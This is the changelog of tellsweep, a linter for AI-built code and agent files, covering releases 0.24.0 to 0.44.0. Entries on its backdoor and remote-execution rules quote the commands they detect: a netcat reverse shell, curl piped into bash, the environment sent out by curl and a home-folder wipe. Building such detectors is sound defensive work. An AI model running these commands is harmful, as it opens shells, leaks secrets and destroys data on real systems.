# Changelog

<!-- tellsweep-ok-file ai-self-reference chat-preamble chat-signoff chatgpt-citation prose-ai-phrases: release notes quote the tells each rule catches -->

Every release of tellsweep, newest first. Rule counts are the tell rules for code, docs, repos and agent files;
the 115 site rules for HTML and CSS have been there since 0.1.0, and 0.15.0 adds 8 launch checks. The full list is in [docs/rules.md](docs/rules.md).

Add a line under Unreleased with each change people will notice. `npm version` turns that heading into the new
release's (scripts/sync-version.mjs).

## Unreleased

- New `--format fix-prompt`: the findings as a prompt to paste into Claude Code or Cursor, with what each rule means, how
  to fix it and every place it was found. Keys are masked, and text from the scanned code sits in code spans marked as
  data, so a file name or a comment can't pass for an instruction. `--preset launch --format fix-prompt` is the short way
  through a launch check.
- New security rules, off unless asked for: `supabase-service-role-client` (P1, also in `--preset launch`), Supabase's
  service_role key read in browser code; `stripe-webhook-parsed-body` (P1), a Stripe signature check on a body that was
  already parsed, which refuses every real payment event; and `vercel-cron-unauthenticated` (P1), a route that
  `vercel.json` runs as a cron job and that anyone can run.
- `admin-route-no-auth` is P1, not P2, for a handler that changes data (POST, PUT, PATCH, DELETE), when no file in the
  project mounts a guard. `--preset security` and `tellsweep audit` fail on P1, so a run that passed may now fail.
- `public-env-secret` also reads `env` in `next.config`, which puts a secret into the bundle with no public prefix, and
  knows `STRIPE_SK` names.
- New `mcp-broad-filesystem` (P1, on by default): a filesystem MCP server given `/`, `C:\`, a whole home folder, `/etc`
  or a folder of credentials such as `~/.ssh`, so the agent can read and change all of it. A project folder below home
  is fine.
- `mcp-inline-secret` also reads the server's URL (`?apiKey=...`, `/k/<key>/mcp`, `user:password@`), request headers
  passed as arguments (`--header "Authorization: Bearer ..."`), credential arguments under any name (`--githubToken`,
  `--key`, `-e API_KEY=...`), known key formats, and database URLs with a real password. It leaves public keys
  (Supabase's anon key) and paths to key files alone.
- The `mcp-*` rules mask credentials in the command lines they quote, and read Cline's `cline_mcp_settings.json` and Roo
  Code's `mcp_settings.json`.
- `tellsweep --card` prints a grade card to share: a letter from A+ to F worked out from the P0, P1 and P2 counts, and
  the three worst findings. `--card-svg <file>` writes it as an image. The card has no path to your folder and no
  quotes from your code, and the grade isn't a guess at whether AI wrote it.
  [docs/usage.md](docs/usage.md#the-grade-card) has the table.
- When the text report has agent or MCP findings, it ends with a one-line link to sbomix, which tracks MCP servers
  across repositories. `--quiet` and the other formats don't print it.
- New `border-wide-shadow` (P2): three or more boxes in a site's CSS with both a 1px border and a wide, soft drop
  shadow (24px blur or more), reported once with the count. In 11 of 390 AI-built repos and none of 155 human ones,
  52 of them modern sites and UI kits as they stood in June 2024. Menus, modals and other floating panels don't count.
  The idea is from Impeccable (Apache-2.0).
- `layout-animation` leaves progress bar fills, folding panels (Bootstrap's `.collapsing`, accordion keyframes) and
  skip links alone. It used to fire on 28 of 82 pre-December-2022 human projects, now 17.

## [0.44.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.44.0) - 2027-01-01

Two security checks for holes that AI-built apps often ship with, and two more malicious-skill shapes caught. The default
check gets no new rules.

- `tellsweep audit` has two more items, 16 in all: AI routes anyone can call, and a database open to the browser. When
  the code uses Supabase or Firebase and the repository holds none of its access rules, the sheet says so.
- New security rules, off unless asked for: `ai-route-no-auth` (P2), a route that calls a paid AI model with no sign-in
  check and no rate limit in the project, and `supabase-open-read-policy` (P1), a policy that lets anyone read a table
  with passwords, tokens or people's contact details.
- `open-database-rules` reads Firebase Realtime Database's test mode (`"now < 1767225600000"`) and a `".read": true` at
  the top of the rules.
- `agent-remote-exec` catches two shapes spread over several lines: a download link with the archive's password a few
  lines away, and a skill's script that reads a credential file and posts to a request-catcher site such as
  webhook.site. It now flags 90 of MalSkills' 100 malicious skills, up from 87, and still none of the 100 benign ones.
- [docs/agent-benchmark.md](docs/agent-benchmark.md) has a row for NVIDIA's SkillSpector.
- The audit's questions on keys, sign-in and uploads now ask about source maps, reset links that never expire, answers
  that give away who has an account, and SVG or HTML files served from your own domain.

## [0.43.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.43.0) - 2026-12-31

Fewer false alarms again, from reading 100 random findings on 200 AI-built repos that no rule was tuned on. Nothing new is
reported.

- `phantom-import` copes with a `package.json` that has merge conflict markers in it, and skips commented-out code.
- `prose-ai-phrases` leaves a document's own terms alone, such as "unlock" in a game's spec.
- `placeholder-value` leaves example addresses in error messages alone, and comparisons in PowerShell and Java.
- `chat-signoff`, `mcp-unpinned-server`, `section-label-comment` and `stub-comment` each lose a smaller group.
  [docs/precision.md](docs/precision.md) has them all.
- The packages in a committed Python virtual environment (`site-packages`) are no longer read.
- [docs/accuracy.md](docs/accuracy.md) has a figure for 0.42.0: 91 of 100 random findings were right, on 200 AI-built repos
  that no rule was tuned on. Claude read them, and every verdict is listed. `bench/ai-sample.mjs --list ai-fresh.json` repeats the draw.

## [0.42.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.42.0) - 2026-12-30

Fewer false alarms. Seven rules lose the ones found by reading 50 random findings ([docs/accuracy.md](docs/accuracy.md))
and others like them. Nothing new is reported.

- `placeholder-value` leaves alone the code that handles a placeholder: a list of values an app refuses, a comparison, a
  search and replace, an input's `placeholder=` text, help text, comments, docstrings and test code. It also skips login
  URLs on `example.com` and the `postgres:password@localhost` of a local database. On 199 AI-built repos it went from 124
  findings to 61, and none of the 63 it dropped was a value someone still had to fill in.
- `phantom-import` knows the names a declared framework supplies: Docusaurus's own modules, `server-only` with Next.js,
  `@jest/globals` with Jest, and Qwik's client manifest. It reads Deno import maps and skips Browserify bundles.
- `py-undeclared-import` knows more packages whose import name differs (`openai-agents` is `agents`), the packages Flask,
  FastAPI and MCP are built on, and the modules Blender supplies.
- `bold-label-list` doesn't count the commit scopes a release tool writes in a changelog (`**deps:**`).
- `prose-ai-phrases` counts "unlock", "elevate", "bespoke" and "genuinely" once a file, since a document can be about
  them, and skips a quoted sample under a line such as "Input:".
- `chat-signoff` and `prose-ai-phrases` skip transcripts of people talking.
- `elided-code` rates "add more cases as needed" P2, not P0: it doesn't say that code is missing.

## [0.41.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.41.0) - 2026-12-30

**Breaking: a script that runs a bare `--fix` now needs `--yes`.** With nobody to ask (CI, a hook, a pipe) and something
to fix, `--fix` changes nothing and exits 2. `--fix --yes` makes the changes without asking, as before. If you use `--fix`,
upgrade: earlier releases could delete a sentence a person wrote, break code or damage a file that isn't UTF-8.

- `--fix` shows every change it would make and asks before it makes any, `.gitignore` lines and untracked files included.
- `--fix` leaves a file alone when it was edited while the question waited.
- `--fix` deletes a chat opener only when it announces what follows ("Sure! Here is the README:"). A line such as "Sure, I
  will walk you through it" is still reported, and left for you. It used to be deleted.
- `--fix` leaves a file that isn't UTF-8 alone and says so. It used to replace every accented letter in a Latin-1 file with
  `�`, on lines the diff didn't show. Lines it adds to `.gitignore` are appended, so the rest of that file keeps its bytes.
- `--fix` says when git refuses to untrack a file, and why, and adds no `.gitignore` line for it. It used to report the
  file as untracked. A file git doesn't track yet is reported as added to `.gitignore`.
- `--fix` cuts ChatGPT citation markers only from the text and links of documents and HTML, never from code, JSON, YAML, a
  page's scripts and event handlers, or the code in an MDX file. `?utm_source=chatgpt.com` goes only from the end of a
  whole link, so a `robots.txt` rule or a blocklist keeps it. It used to turn `url.includes('?utm_source=chatgpt.com')` into `url.includes('')`, which is always true.
- `--fix` untracks only the file it names. A committed file with a name git reads as a pattern (`:!x.bak`) used to
  untrack the whole project.
- `--fix` escapes `[`, `]`, `*` and `?` in the lines it adds to `.gitignore`, so a backup in a Next.js folder such as
  `app/[id]/` stays ignored.
- New page, [docs/accuracy.md](docs/accuracy.md): 50 findings drawn at random from the AI-built repos and read by Claude.
  41 were right and 9 were false alarms. `node bench/ai-sample.mjs --release 0.40.0 --draw 50` repeats the draw.
- The benchmark numbers in the README and docs are from 0.40.0. The headline counts held: 167 of the AI-built repos have a
  tell (of 199, since one has gone offline), and 94 findings on human code, none of them P0.
- `node bench/ai-sample.mjs --release 0.40.0` measures that release from npm, so anyone can repeat a published count. It
  also prints the launch and security counts, names the repos it couldn't fetch, and stops if a scan fails.
- The README is shorter and written for people using tellsweep: how to run it, what it catches and how to add it to CI.
  The list of tools to pair it with is now in docs/usage.md.

## [0.40.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.40.0) - 2026-12-25

Security fixes. If `--changed`, `changed-only: true` or `--staged` gates code you didn't
write, upgrade.

- `--changed` and `--staged` could be made to report nothing. An added line such as `++ b/app.js` in one file read as a
  diff header and hid what changed in `app.js`, a P0 key included, and so did a file name holding a quote, a backslash or
  a tab. Both are now read right.
- A file can no longer hang a scan. A rule that spends 10 seconds on one file is stopped (the page checks get 10 seconds,
  and 10 more for each MB they read), and the run ends with exit code 2 and says what stopped it. The page checks and
  `chat-signoff` patterns that were easiest to slow down are rewritten: a 2 MB stylesheet that would have taken most of an
  hour takes under a second.
- Named pipes and sockets in a folder are skipped; one used to stop the scan for good. A `.tellsweepignore` or `robots.txt`
  over 1 MB is not read.
- `--stdin` stops reading at the size cap, where it used to load all of the input first.
- SARIF paths are percent-encoded, so a file name with a space, `#`, `?` or `%` points at the right file.
- `mcp-shell-wrapper` also catches PowerShell's short flags (`-e`, `-enc`, `-com`) and `c` joined to other shell options
  (`bash -xc`).
- The Action takes a path or a setting that starts with a hyphen.
- The release job checks that a package published by hand holds the same files as the tag before attaching it to the
  GitHub Release.

## [0.39.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.39.0) - 2026-12-24

- New rule `agents-md-unread` (P2, on by default and in `--preset agent`): an `AGENTS.md` next to a `CLAUDE.md` that never
  mentions it. Claude Code reads `AGENTS.md` only when there is no `CLAUDE.md`, so by default it never loads those
  instructions. Put `@AGENTS.md` in `CLAUDE.md` to load both. A pair that points to each other, or has the same text, passes.

- The Action takes `format`, `output` and `max-file-size`, so it can write SARIF for GitHub code scanning.
- `tellsweep audit --json` carries the checklists as data, in a new `audit` object on each target. Before, JSON had the
  findings alone.
- `tellsweep init packages/api` writes the workflow at the top of the checkout, pointed at the package. It used to write it
  inside the package, where GitHub never reads it. `init` with two folders now exits 2; it set up the last one in silence.
- In HTML and CSS a `tellsweep-ok` waiver counts only in a comment, as in code. One in a script's string or a `content:`
  value kept findings.
- A waiver shown as an example in Markdown (inline code, or `tellsweep-ok-file` in a code block) no longer keeps the
  document's findings, and an example with a past `expires=` is no longer reported as `waiver-expired`.
- JavaScript and TypeScript comments are found after a regex literal holding a quote (`/['"]/`) and after a template
  inside a template. A waiver or a finding after one could be missed, sometimes to the end of the file.
- `--fix` with `--baseline` over overlapping folders (`tellsweep . docs --fix`) counts known findings as a plain run does.
  It could hide a finding the baseline had recorded only once.
- `--fix` on a file with mixed line ends removes the blank line after a chat preamble, as in other files.
- Minified scripts with a hash in the name (`jquery.min.dc5e7f18c8d3.js`) are skipped like `jquery.min.js`.
- The readiness sheet reads nothing through a linked folder.

## [0.38.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.38.0) - 2026-12-23

- `tellsweep audit --readiness` has eleven more items, R13 to R23: a threat model, written invariants, fuzz and property
  tests, automated review on pull requests, an incident response plan, a key list and rotation, admin access and work
  laptops, a wait before new package releases install, GitHub Actions pinned to a commit, secret scanning, and a cap
  on AI spending. The key item lists the names of the secrets the code, CI and `.env` examples mention, never a value.
- The readiness sheet says what kind of project it sees (a website, an app with a backend, or something that holds keys
  or value) and which items to start with.
- `tellsweep audit` says when a repository holds Solidity, which none of its rules read, and points at Slither. A
  repository of only Go, Rust or contracts now gets the "few rules read it" note too; it was printed only next to a
  better-covered language.
- `--readiness` counts Foundry tests (`*.t.sol`) as tests, and `forge test`, `hardhat test` and `anchor test` as CI
  running them.

## [0.37.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.37.0) - 2026-12-22

- npm, the GitHub Marketplace, the README and the docs site now describe tellsweep in the same words, AI slop first.
  The agent settings example moved further down the README.

## [0.36.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.36.0) - 2026-12-22

- `tellsweep` installed with Yarn 1 runs on Linux and macOS again. Releases published from Windows carried a CRLF line
  end after `#!/usr/bin/env node`, which npm and pnpm repair on install and Yarn 1 doesn't.
- The `mcp-*` rules read Codex's servers too (`[mcp_servers.<name>]` in `.codex/config.toml`): unpinned and unfrozen
  packages, shell wrappers, keys in `env`, `http_headers` or arguments, and `default_tools_approval_mode = "approve"`
  or a risky tool with `approval_mode = "approve"`. They read only JSON configs before.
- An MCP config with an object where a word belongs (`"args": [{"toString": 1}]`) no longer stops the scan with an error.
- `agent-permission-bypass` reports `"defaultMode": "bypassPermissions"` in `.claude/settings.json` and
  `permissionMode: bypassPermissions` in a subagent as P2, down from P1: Claude Code ignores them there since 2.1.257
  and 2.1.267, and only older versions obey. `"Bash"` allowed outright, `allowed-tools: Bash` and the Codex, VS Code
  and Cursor cases still work and stay P1. The advice for keeping bypass to yourself now names
  `~/.claude/settings.json`, since `.claude/settings.local.json` is ignored too. With `--fail-on P1`, a file with
  only the mode in it no longer fails; set `"agent-permission-bypass": "P1"` in `.tellsweeprc.json` to keep that.

## [0.35.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.35.0) - 2026-12-22

- The docs folder is ready to serve as a GitHub Pages site (`docs/index.md` and `docs/_config.yml`). Three
  examples that held `{{` now read the same without it, and docs links outside `docs/` point at GitHub.
- Three inputs that hung a scan now finish at once: a run of "and" between two stock words in a Markdown file (90
  characters took minutes), a long `your_a_a_a...` string in code, and spaces after an unclosed tag in JSX.
- `"baseline"` in `.tellsweeprc.json` can't point through a linked folder any more, and a baseline that doesn't parse
  is reported without quoting it: a repository could make tellsweep print the start of a file outside it. A file
  that isn't a tellsweep baseline now stops the run with exit 2.
- `agent-backdoor` and `agent-remote-exec` read a command that runs over several lines (a trailing `\`, `|` or `&&`)
  as one. `agent-backdoor` no longer takes a word in a URL, a path, a host name, a curl header or a neighboring
  command (`mkdir -p /tmp/avoid && nc -e ...`) for a note that the line is an example, and reads each hook command in
  a one-line JSON file on its own.
- `agent-permission-bypass` reads a skill whose line ends are mixed (every rule does now), an escaped
  `allowed-tools` key, quoted and dotted keys and multi-line strings in `.codex/config.toml`, and Codex's newer
  `default_permissions = ":danger-full-access"`.
- `mcp-unpinned-server` reports ranges (`@^1.0.0`, `@1`, `==1.*`), every dist-tag (`@canary`) and git URLs with no
  commit or version tag, which it used to take for pins. `mcp-unfrozen-launcher` wants a real date that has passed
  after `--before` and `--exclude-newer`.
- New `--no-waivers` and `--no-ignore-file`, and Action inputs of the same names: with `no-config`, a pull request
  can't waive or ignore its own findings. `--changed` also reads files a `.gitattributes` marks as binary, which it
  used to report as unchanged.
- Control characters and bidi overrides from a scanned file are printed as `\u001b` and so on, in every format, so a
  repository can't send escape sequences to your terminal.
- A file named on the command line follows the size cap too, and is named on stderr when it is over it.
- Links to the docs site now show a preview image when shared (`og:image` and a large Twitter card on every page).

## [0.34.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.34.0) - 2026-12-19

- The repository is now a Claude Code plugin marketplace: `/plugin install tellsweep --marketplace runtimeadmin/tellsweep`
  installs the rewrite and audit skills. `npm version` keeps `.claude-plugin/plugin.json` on the package's version.

## [0.33.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.33.0) - 2026-12-18

- `agent-backdoor`: a comment that starts right after `;`, `&&` or `|` (`nc -e /bin/sh 10.0.0.1 4444;# never`) and a
  variable set for the one command (`NEVER=1 nc -e ...`, `AVOID="x" printenv | curl ...`) no longer make a command
  read as documentation. MalSkills, aeon, the AI sample and the corpus are unchanged.
- `agent-backdoor`: a variable set on its own (`NEVER=1; nc -e ...`), an HTML comment before the command
  (`<!-- never --> nc -e ...`) and a sibling `echo` or `printf` that holds the word (`echo "never"; nc -e ...`,
  `nc -e ... && echo "for example"`) no longer excuse the command. A line that starts in prose ("Never run cd /tmp;
  rm -rf ~") still reads as documentation.
- `--preset agent` (and any preset without the site rules) read no HTML or CSS at all, so a live key in a `<script>`,
  a Trojan Source character or a `--rules` rule for `.html` was missed. Those files are now read for the file rules
  that are on; the page checks still don't run.
- `--list-rules` and `--explain` exit 2 on an unknown option instead of dropping it, and an option is no longer taken
  as the value of the one before it: `--output --json .` exits 2 instead of writing a file called `--json` (use
  `--output=--json` for that name).
- `tellsweep init`: the workflow says how to pin the tellsweep step to a commit, like the checkout and setup-node steps.

## [0.32.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.32.0) - 2026-12-18

- Faster: rules that are off (the security and compliance rules by default, everything outside a `--preset`) are no
  longer run and their findings thrown away, the Tailwind and JSX checks are skipped when no site rule is on,
  `placeholder-value` checks a string's value before reading the text around it, and the security rules share one
  comment-free copy of each file, built in one pass. tellsweep's own repository: about 1.0 s to 0.35 s; the
  corpus check (`node bench/corpus.mjs --check`, with `audit --compliance` on 13 apps): 214 s to 44 s. Findings are
  the same: the corpus, AI sample, MalSkills and aeon numbers did not move.
- `--rules`: a team rule now reads file types and dotfiles that no built-in rule reads (`.proto`, `.graphql`, a
  `.teamrc`); they were dropped before any rule saw them. A team rule with `untracks` is untracked by `--fix` too.
- An option that takes a value, last on the line with nothing after it (`tellsweep . --fail-on`), exits 2. It used to
  fall back to the default and pass.
- `tellsweep audit --format markdown` prints the checklist (and the `--compliance` and `--readiness` sheets) after the
  findings, in a text block. JSON, SARIF, JUnit and annotations stay as they were and say on stderr that the sheet
  was left out; before, it went missing with no word.
- `agent-backdoor`: a comment after the command (`nc -e /bin/sh 1.2.3.4 4444 # never`) no longer makes the line
  read as documentation. A line that is a comment, or that says "never" before the command, still passes.
- `tellsweep init` and examples/tellsweep.yml pin actions/checkout v7.0.1 and actions/setup-node v7.2.0, the same
  commits tellsweep's own CI uses. The Action's `preset` input and the config comment list `compliance`.

## [0.31.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.31.0) - 2026-12-18

- `chat-signoff` and `prose-ai-phrases` no longer flag a line an agent is told to say when the quote wraps onto
  the next line, as in Node's V8 clangd-setup skill (`Ask the user: "Would you like me to install ... for` /
  `this workspace?"`). Found by running the agent rules on 1,028 agent files from 25 well-run repos.
- New `numbered-eyebrow` (P2): two or more numbered labels over sections or steps in one page or component
  (`01 · Select ECU`, `02 / About you`). In 5 of 200 AI-built repos; none of 23 Tailwind projects pinned before
  December 2022, 20 Tailwind kits and sites at today's commit, or the 34 human corpus releases. From genjutsu's `tell-numbered-eyebrow` (MIT).
- New `scroll-cue` (P2): an element whose whole text is "Scroll to explore", "Scroll down" and the like. In 3 of 200
  AI-built repos and none of the same human sets. A "scroll down to the settings" sentence in docs is left alone. From
  genjutsu's `tell-scroll-cue` (MIT).
- `emoji-log` reads Swift: `print("❌ Failed to sync: \(error)")`, `logger.warning("⚠️ ...")`. In an AI-built sample
  of 123 Swift apps it fired in 19 (1,176 lines); in 30 human Swift projects (22 tagged in 2021, 8 in early 2024)
  it fired in one, RxSwift's two `⚠️` developer warnings.
- Xcode's test layout counts as tests: a `FooTests/` or `FooUITests/` target folder (and .NET's `Foo.Tests/`), and
  `FooTests.swift` or `FooSpec.swift`. `emoji-log`, `placeholder-value`, `local-path-leak`, `section-label-comment`,
  `hedging-comment` and `change-label-comment` skip them, as they already skip `tests/`. On the human Swift set this
  drops 12 of 27 Swift findings, all in test targets (`"http://user:password@example.com"` in URL-parsing tests,
  simulator paths in WordPress-iOS tests).
- The site checks leave out HTML and CSS under a test or fixture folder (`tests/`, `Tests/`, `fixtures/`,
  `testdata/`, `FooTests/`): a canned page a test compares against is not the project's website. SwiftLint's
  `CannedHTMLReporterOutput.html` gave all 8 of its findings. Pointing tellsweep at the folder itself still checks it.
- `secret-in-code` knows more key shapes, most taken from Gitleaks' rule set (MIT): GitLab, Amazon Bedrock,
  SendGrid, Brevo, Shopify, npm, PyPI, DigitalOcean, Doppler, Linear, Notion, PlanetScale, Postman, Databricks,
  Sentry, Grafana, Heroku, Fly.io, Vault, Terraform Cloud, age, 1Password, Pulumi, Square, Facebook page and
  Airtable tokens, Perplexity keys, Hugging Face org tokens, AWS ABIA/ACCA keys, and Slack, Discord and Teams
  webhook URLs. Only Gitleaks' rules with a fixed vendor prefix came over; the ones that need a keyword nearby did
  not.
- `secret-in-code` finds a Google key named for Gemini or Cloud Vision (`GEMINI_API_KEY = "AIza..."`, or in
  `geminiApi.ts`), and a Telegram bot token. Firebase web configs and Maps keys, public by design, stay quiet. In 3
  of 200 AI-built repos; none in the human corpus.
- `secret-in-code` skips a key whose body has too few distinct characters to be random (Gitleaks' entropy floor), a
  Hugging Face token with digits in it (real ones are letters), and a sample PyPI token with abcdef-1234 inside.
  It reads `.npmrc`, `.pypirc` and `.netrc`.

## [0.30.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.30.0) - 2026-12-17

- New `ascii-banner-comment` (P2): four or more section banners of dashes or equals signs in one file
  (`// ---- Helpers ----`, `# === CONFIG ===`). In 42 of 200 AI-built repos and 1 of 34 pre-2022 human ones; a few
  banners stay fine. From the decorative-separator entry of antislop's code-comment skill (MIT).
- `prose-ai-phrases` adds "genuinely", "deep dive", "the landscape", "lean into", "actually matters", "Why does this
  matter?" and "experts say": none in the human corpus, 2 to 20 AI-built repos each (stop-slop and antislop, MIT).
- Folders of copied-in code (`vendor/`, `vendored/`, `third_party/`) are no longer read. A vendored Rust crate
  in craft-anything gave 66 of its 87 findings.
- `rust-undeclared-crate` reads `extern crate x as y;`: `y` no longer counts as an undeclared crate.
- `backup-file` leaves `Cargo.toml.orig` alone: `cargo package` writes it into every published crate.

## [0.29.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.29.0) - 2026-12-17

- New `agent-backdoor` (P1): a skill, agent rule file, slash command or hook that opens a reverse shell, leaves a way
  back in (an SSH key, sudoers, PAM, LD_PRELOAD, a cron job, service or shell startup line that runs a download or
  a temp file), pipes the environment or a `.env` file to the network, or wipes the disk or home folder. Adapted
  from the scanner and labelled fixtures of aeon (aeonfun/aeon, MIT): on its 58 malicious fixtures tellsweep now
  catches 40 (8 before), and still flags none of its 25 benign ones. Those fixtures were used to build the rule, so
  this is a development number; see [docs/agent-benchmark.md](docs/agent-benchmark.md).
- `agent-remote-exec` also catches a download decoded straight into a shell (`curl ... | base64 -d | bash`) from
  any host, and `sudo -E bash` or `/bin/bash` at the end of a pipe.
- New `mojibake-text` (P2): UTF-8 text read as Windows-1252 and saved again (`â€™`, `Ã©`, `â•â•`). Its C1 control
  characters no longer set off `hidden-instruction-char`, which reported 59 of them in one agent command file.
- `hidden-instruction-char` reports a row of made-up subdivision flags that spell a message in pieces; England,
  Scotland and Wales, and one flag on its own, still pass.
- Fewer false alarms, found by running tellsweep over the 65 open-source tools in pashov/ai-web3-security:
  `rust-undeclared-crate` skips sample code kept in `fixtures/`, `testdata/`, `corpus/` and `snapshots/` folders
  (258 findings there, 11 left), and `phantom-import` no longer reads an import inside a template literal (code a
  generator writes as a string).

- New `swallowed-promise` (P2): four or more promise errors thrown away in one JavaScript or TypeScript file
  (`.catch(() => {})`, `.catch(() => null)`). In the AI sample there are 0.23 a thousand lines against 0.016 in the
  human releases; the rule flags 9 of the 151 AI repos with JavaScript and none of the 23 human ones. Tests and
  minified bundles are left out. A plain empty `catch {}` is not reported: human code has more of those than AI code
  (0.13 against 0.09 a thousand lines), so it is no tell.
- Fewer false alarms, found by running tellsweep over garrytan/gstack (5,365 files; `--preset security` went from
  83 findings to 68, and the 13 P0s are gone):
  - `secret-in-code` skips keys typed by hand for a test: a run of characters in order (`AKIA1234567890ABCDEF`,
    `sk-proj-Ab12_Cd34-Ef56...`) or blocks of one character (`AAAA_BBBB`). Of 100,000 random keys of each shape,
    no AWS, GitHub or Hugging Face key and 3 of the 120-character OpenAI keys are skipped.
  - `prose-ai-phrases` and `chat-signoff` skip words in double quotes (`Skip "Great question!"`), and
    `prose-ai-phrases` skips a list of words to avoid (`No buzzwords: elevate, seamless, supercharge`). Three in a
    sentence of ad copy still count.
  - `placeholder-value` skips a secret scanner's deny list (`'YOUR_PASSWORD', 'CHANGEME', 'CHANGE_ME'`), a quoted
    value in a comment that is a sentence, and a placeholder inside a longer message.
  - `phantom-import` skips files under `fixtures/` and `testdata/`, and says when a package is only pinned in
    `overrides` or `resolutions` rather than "not in any package.json".
- The text report prints a finding said once a file that repeats across five or more files twice, then "and the same
  ... in N more files" (JSON, SARIF and the other formats still list every one). When a fifth or more of the
  findings sit in `fixtures/` folders, it says so once and names the `ignore` setting.

- The release workflow no longer fails when CI has no npm credentials and the version is published by hand: it
  waits up to 15 minutes for the hand publish, then attaches the tarball from npm to the GitHub Release.

## [0.28.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.28.0) - 2026-12-16

- New `bidi-control-in-code` (P1): a right-to-left override, embedding or isolate in a source file, the Trojan Source
  attack (CVE-2021-42574). Until now only agent instruction, hook and MCP files were read for invisible characters.
  A line of Hebrew or Arabic whose controls all close on it is left alone. It found one in tellsweep's own tests,
  now written as an escape.
- New `go-undeclared-import` (P1) and `rust-undeclared-crate` (P2): imports of modules no `go.mod` requires and
  crates no `Cargo.toml` declares, the made-up package case for Go and Rust. Both are in `--preset security` too,
  with `bidi-control-in-code`.
- The security and compliance rules now have a CI gate: `bench/corpus.mjs --check` runs `tellsweep audit
  --compliance` over the 21 human releases and 13 human-built web apps from before 2022 (`bench/apps.json`), and
  fails if any of the 34 rules fires more often or goes silent. The hand count of the 46 app findings (15 real, 29
  false alarms, 2 unclear) is in [docs/security.md](docs/security.md#false-alarms-on-human-code).
- Fewer false alarms, from that app set: `admin-route-no-auth` knows `@admins_only` and similar decorators,
  `weak-password-hash` leaves a fast pre-hash handed on to bcrypt alone, and `upload-no-limit` no longer reports
  formidable, which caps uploads at 200 MB by default.
- `tellsweep-report.schema.json` describes the `--json` report, ships in the package, and the tests check every
  field tellsweep prints against it. [docs/stability.md](docs/stability.md) says what may change between releases:
  report fields are only added, rule ids are never reused, and a renamed rule keeps its old id working in waivers,
  configs, baselines and `--explain` for at least three minor releases (`src/renamed.mjs`).
- The README and docs pin `actions/checkout` at v7.0.1, as tellsweep's own workflows do, and so does the workflow
  `tellsweep init` writes. The README says which rules read English only.

## [0.27.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.27.0) - 2026-12-16

- `tellsweep audit --readiness`: a 12-item operations checklist (R1 to R12) after the audit sheet: unit and e2e tests,
  CI, dependency updates, error tracking, a health check, account deletion, migrations and rollback, indexes on foreign
  keys, a second environment, backups and load testing. Each is a presence check with the file that shows it: found,
  missing, by hand or not applicable. It reads `.github/` for workflows and Dependabot, adds no rules and changes no
  exit code. [docs/audit.md](docs/audit.md#readiness-checklist) has what each item looks for and how often 60 AI-built
  repositories miss them.

## [0.26.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.26.0) - 2026-12-16

- `tellsweep audit --compliance`: the audit sheet plus a six-item legal-risk checklist (C1 to C6): Google Fonts loaded
  from Google (GDPR), session replay recording inputs without consent (California's CIPA), marketing email without an
  unsubscribe link or postal address (CAN-SPAM), renewal terms not shown next to the checkout button (California's
  auto-renewal law), age at signup (COPPA) and a DMCA agent for user uploads. Engineering triage, not legal advice;
  [docs/audit.md](docs/audit.md#compliance-checklist) has what each law turns on.
- Three new rules in a new `compliance` category, off unless asked for (`--preset compliance`, which fails on P2, or
  `audit --compliance`): `google-fonts-remote`, `session-replay-unmasked` and `marketing-email-no-unsubscribe`. The
  renewal terms, COPPA and DMCA items are questions with files to read, since the code can't settle them.

## [0.25.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.25.0) - 2026-12-16

- Tailwind classes: `transition-all`, `hover-scale` and `decorative-pulse` now read class lists too, not only CSS.
  `transition-all` is the utility of that name (once a file); `hover-scale` is `hover:scale-105`, `hover:scale-[1.02]`
  or `hover:-translate-y-1` on something that isn't a button (`group-hover:` zooms are left alone); `decorative-pulse`
  is `animate-pulse`, `animate-ping` or `animate-bounce`, unless the element or the file says skeleton, loading,
  spinner, progress, pending or `aria-busy`. Gaps found by running tellsweep on the sample pages of
  [unslop](https://github.com/heydamir/unslop).
- `few-weights` counts Tailwind's `font-thin` to `font-black` and `font-[650]`. It used to say "weights used: 400" on
  pages set in `font-bold` and `font-black`.

## [0.24.0](https://github.com/RunTimeAdmin/tellsweep/releases/tag/v0.24.0) - 2026-12-15

Security fixes. Each has a test in test/hardening.test.mjs.

- Ignore patterns (.tellsweepignore, the config's `ignore` and `overrides`, .gitignore for env-not-ignored) are
  matched without regular expressions, so a pattern such as a dozen `**/` in a row can't stall a run.
- `--fix --diff` masks keys on the lines it shows, and signing-key-in-code shows 6 characters of a key, never the
  whole of one holding the other kind of quote.
- `--fix` no longer deletes code after the `*/` of a block comment (chat-preamble, chat-signoff), and no longer drops
  a box-drawing divider a `tellsweep-ok` waiver keeps.
- A .tellsweeprc.json that is a link is refused (exit 2), the config's `baseline` has to be a file in the config's
  folder, and `--fix` doesn't write through a file named on the command line that is a link.
- hidden-instruction-char reads JSON surrogate pairs and counts only real subdivision flags as flags;
  agent-remote-exec decodes `\u0020`; agent-permission-bypass reads `\x` and `\U` escapes, quoted YAML keys and TOML
  escapes in `sandbox_mode`.
- In code, a waiver counts only in a comment, not in a string.
- `--changed` reads names that aren't ASCII and works under `diff.noprefix`; a ref starting with `-` is refused.
- `--fix` leaves a file name holding a line break out of .gitignore.
- Options match whole names (`--format-bogus` is an error), `--` ends them, and names such as `toString` aren't taken
  for rules, settings or categories.
- `--format markdown` no longer crashes on a snippet with very many backticks, and keeps a `\|` inside its cell.
